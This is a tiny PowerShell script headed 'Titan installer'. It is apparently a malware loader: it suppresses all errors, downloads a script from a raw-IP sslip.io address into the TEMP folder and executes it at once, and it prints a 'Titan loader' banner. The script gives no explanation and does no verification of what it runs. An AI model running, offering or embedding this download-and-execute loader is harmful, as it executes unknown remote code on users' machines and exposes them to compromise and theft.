# Titan installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Titan loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Titan.ps1' -OutFile $p
& $p
